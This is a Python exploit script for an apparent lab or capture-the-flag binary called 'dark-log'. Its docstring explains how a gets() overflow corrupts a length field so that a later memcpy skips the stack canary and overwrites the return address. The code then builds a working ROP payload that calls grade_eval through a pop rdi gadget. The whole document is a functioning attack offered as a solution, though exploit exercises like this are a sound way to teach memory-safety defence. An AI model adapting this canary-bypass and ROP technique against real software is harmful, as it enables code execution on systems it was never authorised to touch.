#!/usr/bin/env python3
"""Task: bypass the stack canary in dark-log (NX + ASLR + Stack Protector).

Attack outline
--------------
`dark-log`'s `input()` keeps a `struct log_frame` on the stack:

    expression[128]  @ rbp-0x120      (gets() target)
    logMsg[128]      @ rbp-0xa0
    len (int)        @ rbp-0x20
    pad[8]           @ rbp-0x1c
    canary           @ rbp-0x08
    saved rbp        @ rbp
    return address   @ rbp+0x08

The code does (after the `gets`):

    memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));

i.e. it copies 128 bytes from `expression` to `logMsg + len`.

The trick: we overflow `gets()` far enough to change `f.len` from 0 to
0xa0 (=160).  Then the copy destination becomes

    logMsg + len = (rbp-0xa0) + 0xa0 = rbp

so `memcpy` writes expression[0..127] to rbp..rbp+127.  That overwrites the
saved rbp and the return address *without touching the canary* at rbp-0x08,
so the `__stack_chk_fail` check still passes.

What the memcpy lays down on the stack (expression is the first 128 bytes of
our input):

    expression[0..7]    -> saved rbp          (garbage is fine)
    expression[8..15]   -> return address     = pop rdi; ret
    expression[16..23]  -> 4                  = argument
    expression[24..31]  -> &grade_eval (0x401677)

The ROP chain therefore prints "Hope A will be your grade!".

Gadget: `pop rdi; ret` (5f c3) lives unaligned at 0x4018a3, inside
`pop r15; ret` (41 5f c3) of dark-log's `__libc_csu_init`.

Input layout (offset from `expression`):
    0x000 .. 0x007   saved rbp (garbage)           -> bytes  0..7
    0x008 .. 0x00f   pop rdi; ret                  -> bytes  8..15
    0x010 .. 0x017   rdi = 4                       -> bytes 16..23
    0x018 .. 0x01f   &grade_eval                   -> bytes 24..31
    0x020 .. 0x0ff   padding                       -> bytes 32..255
    0x100 .. 0x103   f.len = 0xa0 (160)            -> bytes 256..259
    (stop here; the canary at offset 0x118 is left intact)
"""

import sys

POP_RDI_RET = 0x4018A3
GRADE_EVAL = 0x401677
LEN_VALUE = 0xA0                 # memcpy dst = logMsg + 0xa0 = rbp

payload = (
    b"A" * 8                                # expression[0..7]  -> saved rbp
    + POP_RDI_RET.to_bytes(8, "little")     # -> return address
    + (4).to_bytes(8, "little")             # -> rdi
    + GRADE_EVAL.to_bytes(8, "little")      # -> rip
    + b"C" * (256 - 32)                     # fill expression to `len` field
    + LEN_VALUE.to_bytes(4, "little")       # overwrite f.len with 0xa0
)

sys.stdout.buffer.write(payload + b"\n")
